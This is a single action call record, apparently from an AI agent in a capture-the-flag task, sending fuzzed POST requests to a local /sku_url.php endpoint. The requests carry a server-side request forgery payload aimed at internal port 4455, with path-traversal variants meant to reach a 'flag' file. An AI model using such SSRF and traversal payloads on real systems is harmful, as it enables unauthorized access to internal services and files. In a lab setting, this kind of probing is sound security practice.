# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-requests":5,"packet":"POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nurl=http%3A%2F%2F127.0.0.1%3A4455%2F{{params(p)}}","variables":{"p":["sku_transfer%2F..%2Fflag","flag%2F","%2E%2E%2Fflag","static%2Fflag","uploads%2Fflag"]}},"identifier":"ssrf_4455_flag_paths"}
```

